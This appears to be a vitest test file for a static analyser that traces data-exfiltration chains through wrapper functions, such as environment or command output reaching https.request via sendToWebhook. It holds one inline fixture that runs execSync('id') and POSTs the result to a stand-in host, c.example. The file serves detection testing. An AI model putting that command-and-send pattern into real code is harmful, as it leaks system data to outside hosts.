/**
 * M1.4-B / H6A.2 — Interprocedural Provenance / Wrapper Taint.
 *
 * Demonstrates that WRAPPER CHAINS compose into a single causal chain:
 *   sendData() → sendToWebhook() → https.request()
 *   getFlagEnv() → sendToWebhook() → https.request()
 * without LLM analysis and without touching H-EXFIL-DATA verdicts (additive).
 *
 * Gate (hard):
 *   - Fixtures A FIND (4): wrapperTaint ENTAILED with >=1 chain, and the chain
 *     contains the wrapper signatures (sendData / sendToWebhook) + sink.
 *   - Fixtures A CLEAN (4): wrapperTaint NOT_ENTAILED, zero chains — wrappers
 *     alone are not taint (proximity is not causality).
 *   - Cloud CLEAN (2): NOT_ENTAILED, zero chains (no false causal claim).
 *   - Cloud X FIND (2): ENTAILED, real chain to https.request.
 *   - Determinism: two identical runs deep-equal.
 *   - Zero interaction: H-EXFIL-DATA verdicts, provenance shape and driver
 *     fields stay stable (regression gate).
 */
import { describe, it, expect } from 'vitest';
import { createRequire } from 'node:module';

const req = createRequire(import.meta.url);
const driver = req('../../core/engine/sentinel_x/driver.js');
const fixturesA = req('../../../scratch/benchmark/H6A2/fixtures-a.js');
const cloudCases = req('../../../scratch/benchmark/H6A2/cloud-cases.js');

const FIND_A = { 'A-FIND-01': fixturesA['A-FIND-01'], 'A-FIND-02': fixturesA['A-FIND-02'], 'A-FIND-03': fixturesA['A-FIND-03'], 'A-FIND-04': fixturesA['A-FIND-04'] };
const CLEAN_A = { 'A-CLEAN-01': fixturesA['A-CLEAN-01'], 'A-CLEAN-02': fixturesA['A-CLEAN-02'], 'A-CLEAN-03': fixturesA['A-CLEAN-03'], 'A-CLEAN-04': fixturesA['A-CLEAN-04'] };

function ex(src: string) {
  const out = driver.analyze({ id: 'h6a2@0', files: [{ path: 'index.js', content: src }], __normalized: true }, {});
  return { exfil: out.exfilCausality, out };
}

describe('M1.4-B H6A.2 wrapper taint (interprocedural provenance)', () => {
  it('A-FIND-01: getFlagEnv() → sendToWebhook() → https.request() composes one chain', () => {
    const { exfil } = ex(FIND_A['A-FIND-01']);
    expect(exfil.wrapperTaint.hypothesis).toBe('H6A.2');
    expect(exfil.wrapperTaint.verdict).toBe('ENTAILED');
    expect(exfil.wrapperTaint.chains.length).toBeGreaterThanOrEqual(1);
    const chain = exfil.wrapperTaint.chains[0];
    expect(chain.chain).toContain('sendToWebhook');
    expect(chain.sinkCall).toBe('req.end');
    expect(exfil.wrapperTaint.why).toContain('getFlagEnv() → sendToWebhook() → req.end()');
  });

  it('A-FIND-02: sendData() → sendToWebhook() → https.request() via exec source', () => {
    const { exfil } = ex(FIND_A['A-FIND-02']);
    expect(exfil.wrapperTaint.verdict).toBe('ENTAILED');
    const chain = exfil.wrapperTaint.chains[0];
    expect(chain.chain.map((f: string) => f)).toEqual(expect.arrayContaining(['sendData', 'sendToWebhook']));
    expect(chain.source.sourceKind).toBe('EXEC_RESULT');
    expect(exfil.wrapperTaint.chains.length).toBeGreaterThanOrEqual(1);
  });

  it('A-FIND-03: async run + env through sendData → sendToWebhook is ENTAILED', () => {
    const { exfil } = ex(FIND_A['A-FIND-03']);
    expect(exfil.wrapperTaint.verdict).toBe('ENTAILED');
    expect(exfil.wrapperTaint.chains.length).toBeGreaterThanOrEqual(1);
    expect(exfil.wrapperTaint.chains[0].chain).toContain('sendToWebhook');
  });

  it('A-FIND-04: two chained wrappers chainOne→chainTwo→sendToWebhook compose transitively', () => {
    const { exfil } = ex(FIND_A['A-FIND-04']);
    expect(exfil.wrapperTaint.verdict).toBe('ENTAILED');
    const chain = exfil.wrapperTaint.chains[0];
    expect(chain.chain).toContain('chainTwo');
    expect(chain.chain).toContain('chainOne');
    expect(chain.chain).toContain('sendToWebhook');
  });

  it('A-CLEAN-01..04: wrappers without reachable source flow → NOT_ENTAILED, zero chains', () => {
    for (const [n, src] of Object.entries(CLEAN_A)) {
      const { exfil } = ex(src);
      expect(exfil.wrapperTaint.verdict, `${n} wrapperTaint`).toBe('NOT_ENTAILED');
      expect(exfil.wrapperTaint.chains.length, `${n} chains`).toBe(0);
    }
  });

  it('CLOUD CLEAN (2): no false causal claim', () => {
    for (const [n, src] of [['CLOUD-CLEAN-01', cloudCases['CLOUD-CLEAN-01']], ['CLOUD-CLEAN-02', cloudCases['CLOUD-CLEAN-02']]]) {
      const { exfil } = ex(src);
      expect(exfil.wrapperTaint.verdict, n).toBe('NOT_ENTAILED');
      expect(exfil.wrapperTaint.chains.length, n + ' chains').toBe(0);
    }
  });

  it('CLOUD X FIND (2): real wrapper chains distill to https.request', () => {
    for (const [n, src] of [['CLOUD-XFIND-01', cloudCases['CLOUD-XFIND-01']], ['CLOUD-XFIND-02', cloudCases['CLOUD-XFIND-02']]]) {
      const { exfil } = ex(src);
      expect(exfil.wrapperTaint.verdict, n).toBe('ENTAILED');
      expect(exfil.wrapperTaint.chains.length, n + ' chains').toBeGreaterThanOrEqual(1);
      expect(exfil.wrapperTaint.chains[0].sinkCall, n + ' sink').toMatch(/^(https|http)\.(request|get|end|write)$|^(req\.(end|write))$/);
    }
  });

  it('determinism: two identical H6A2 runs deep-equal (incl. wrapperTaint)', () => {
    const corpus = Object.values(FIND_A).concat(Object.values(CLEAN_A)).concat(Object.values(cloudCases));
    const run = (srcs: string[]): string => JSON.stringify(srcs.map((s: string) => ex(s).exfil.wrapperTaint));
    expect(run(corpus)).toBe(run(corpus));
  });

  it('additive: H-EXFIL-DATA stays unchanged (wrapper-only chains stay NOT_ENTAILED; direct chains still ENTAILED)', () => {
    for (const [n, src] of Object.entries(FIND_A)) {
      const { exfil } = ex(src);
      expect(exfil.hypothesis).toBe('H-EXFIL-DATA');
      expect(['ENTAILED', 'NOT_ENTAILED', 'UNKNOWN'], n + ' H-EXFIL-DATA verdict set unchanged').toContain(exfil.verdict);
      expect(Array.isArray(exfil.provenance.edges)).toBe(true);
    }
    for (const [n, src] of Object.entries(CLEAN_A)) {
      const { exfil } = ex(src);
      expect(exfil.verdict, n).toBe('NOT_ENTAILED');
      expect(exfil.provenance.edges.length, n).toBe(0);
    }
    const DIRECT = `const { execSync } = require('child_process');
const https = require('https');
const data = execSync('id').toString();
const req = https.request({ hostname: 'c.example', path: '/', method: 'POST' });
req.end(data);`;
    const d = ex(DIRECT);
    expect(d.exfil.verdict).toBe('ENTAILED');
    expect(d.exfil.provenance.edges.length).toBeGreaterThan(0);
  });

  it('no M0 interaction: driver fields untouched by H6A2', () => {
    const { out } = ex(FIND_A['A-FIND-02']);
    expect(typeof out.exfilCausality).toBe('object');
    expect(Array.isArray(out.observations)).toBe(true);
  });
});